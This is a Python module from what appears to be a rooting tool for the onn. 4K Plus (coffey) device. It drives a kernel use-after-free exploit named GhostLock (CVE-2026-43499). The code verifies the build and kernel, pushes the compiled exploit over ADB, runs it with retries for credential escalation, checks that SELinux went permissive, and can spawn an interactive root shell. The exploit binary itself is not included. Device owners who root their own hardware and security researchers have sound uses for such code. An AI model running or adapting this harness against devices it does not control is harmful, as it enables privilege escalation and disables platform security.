"""GhostLock (CVE-2026-43499) temporary root engine for onn. 4K Plus (coffey)."""
from __future__ import annotations

import subprocess
from pathlib import Path
from typing import Callable

from .config import (
    ASSETS_DIR,
    GHOSTLOCK_BIN,
    GHOSTLOCK_BUILD_SCRIPT,
    load_registry,
    match_temp_root_profile,
)
from .transport import AdbDevice, StopError, require

VALID_GHOSTLOCK_MODES = ("cred", "cred-only", "selftest")
REMOTE_GHOSTLOCK_PATH = "/data/local/tmp/ghostlock"


def resolve_ghostlock_binary(profile: dict | None = None) -> Path:
    """Return the compiled aarch64 ghostlock binary path, or raise a clear StopError."""
    bin_path = (ASSETS_DIR / profile["binary"]) if profile and "binary" in profile else GHOSTLOCK_BIN
    if not bin_path.is_file():
        raise StopError(
            f"Missing compiled GhostLock binary at {bin_path}.\n"
            f"Build it on Linux/WSL with Android NDK (r27d+):\n"
            f"  ANDROID_NDK_HOME=/path/to/android-ndk-r27d bash {GHOSTLOCK_BUILD_SCRIPT}"
        )
    return bin_path


def validate_coffey_device(
    device: AdbDevice,
    registry: dict | None = None,
    strict_version: bool = True,
) -> tuple[dict[str, str], dict, list[str]]:
    """Verify the connected ADB device matches a temp-root profile (coffey) and return warnings."""
    reg = registry or load_registry()
    props = device.getprops("ghostlock-identify")
    prof = match_temp_root_profile(props, reg)
    if prof is None:
        dev = props.get("ro.product.device", "<unknown>")
        abi = props.get("ro.product.cpu.abilist", "<unknown>")
        raise StopError(
            f"GhostLock temp-root requires a supported coffey (arm64-v8a) device; "
            f"got device='{dev}', abilist='{abi}'."
        )

    warnings: list[str] = []
    build_id = props.get("ro.build.id", "")
    expected_build = prof.get("expected_build_id", "")
    if expected_build and build_id != expected_build:
        msg = (
            f"Unsupported coffey build '{build_id or '<unknown>'}' "
            f"(GhostLock requires '{expected_build}')."
        )
        if strict_version:
            raise StopError(msg)
        warnings.append(msg)

    uname_res = device.shell_raw("ghostlock-uname", "uname -r", check=False)
    kernel_rel = uname_res.get("stdout", "").strip()
    expected_kernel = prof.get("expected_kernel", "")
    if expected_kernel and kernel_rel != expected_kernel:
        msg = (
            f"Unsupported coffey kernel '{kernel_rel or '<unknown>'}' "
            f"(GhostLock requires '{expected_kernel}')."
        )
        if strict_version:
            raise StopError(msg)
        warnings.append(msg)

    return props, prof, warnings


def build_ghostlock_args(mode: str = "cred", attempts: int = 6) -> list[str]:
    """Build validated CLI flags for the on-device ghostlock binary."""
    require(mode in VALID_GHOSTLOCK_MODES, f"Unsupported GhostLock mode: {mode}")
    require(1 <= attempts <= 6, f"GhostLock attempts must be between 1 and 6, got {attempts}")
    return [f"--{mode}", "--attempts", str(attempts)]


def parse_ghostlock_output(stdout: str, returncode: int) -> dict:
    """Parse key indicators from ghostlock output."""
    enforce_zero = "enforce=0" in stdout
    init_ok = "init check: attr/current=" in stdout
    hits_full = "hits=3/3" in stdout
    selftest_ok = "selftest" in stdout.lower() and returncode == 0
    return {
        "returncode": returncode,
        "hits_3_of_3": hits_full,
        "selinux_permissive": enforce_zero,
        "init_check_ok": init_ok,
        "selftest_ok": selftest_ok,
        "succeeded": (returncode == 99 and enforce_zero and init_ok) or (returncode == 0 and enforce_zero),
    }


def run_ghostlock_on_device(
    device: AdbDevice,
    mode: str = "cred",
    attempts: int = 6,
    max_retries: int = 3,
    spawn_shell: bool = False,
    on_log: Callable[[str], None] | None = None,
    wait_reconnect: Callable[[str, str], AdbDevice] | None = None,
    registry: dict | None = None,
) -> dict:
    """Push ghostlock to /data/local/tmp and run it on coffey with retry/reboot handling."""
    log = on_log or (lambda _msg: None)
    props, prof, warnings = validate_coffey_device(device, registry=registry)
    for w in warnings:
        log(f"WARNING: {w}")

    bin_path = resolve_ghostlock_binary(prof)
    flags = build_ghostlock_args(mode=mode, attempts=attempts)
    serial = props.get("ro.serialno", "")
    active_dev = device

    for attempt_round in range(1, max_retries + 1):
        log(f"GhostLock round {attempt_round}/{max_retries}: pushing binary to {REMOTE_GHOSTLOCK_PATH}...")
        active_dev.push_checked(bin_path, REMOTE_GHOSTLOCK_PATH)
        active_dev.shell("chmod-ghostlock", "chmod", "755", REMOTE_GHOSTLOCK_PATH)

        if spawn_shell:
            log(f"Launching interactive GhostLock root shell: {REMOTE_GHOSTLOCK_PATH} {' '.join(flags)}")
            cmd = [active_dev.adb_path, "-s", active_dev.target, "shell", "-t", REMOTE_GHOSTLOCK_PATH, *flags]
            proc = subprocess.run(cmd, check=False)
            return {
                "profile_id": prof["id"],
                "mode": mode,
                "interactive": True,
                "returncode": proc.returncode,
                "round": attempt_round,
            }

        env_prefix = "GHOST_EXEC=0 " if mode != "selftest" else ""
        shell_cmd = f"{env_prefix}{REMOTE_GHOSTLOCK_PATH} {' '.join(flags)}"
        log(f"Running `{shell_cmd}` (probabilistic UAF; may take ~20-40s or reboot)...")
        res = active_dev.shell_raw("run-ghostlock", shell_cmd, timeout=120, check=False)
        parsed = parse_ghostlock_output(res.get("stdout", ""), res.get("returncode", -1))
        if parsed["succeeded"] or (mode == "selftest" and parsed["selftest_ok"]):
            log("GhostLock succeeded!")
            return {
                "profile_id": prof["id"],
                "mode": mode,
                "interactive": False,
                "round": attempt_round,
                **parsed,
            }

        log(
            f"GhostLock round {attempt_round} did not complete cleanly "
            f"(rc={parsed['returncode']}, enforce=0:{parsed['selinux_permissive']})."
        )
        if attempt_round < max_retries and wait_reconnect is not None and serial:
            log("Checking / waiting for ADB reconnect in case device rebooted...")
            active_dev = wait_reconnect(active_dev.target, serial)

    raise StopError(
        f"GhostLock did not succeed after {max_retries} rounds. "
        "Re-run after the device settles on ADB."
    )
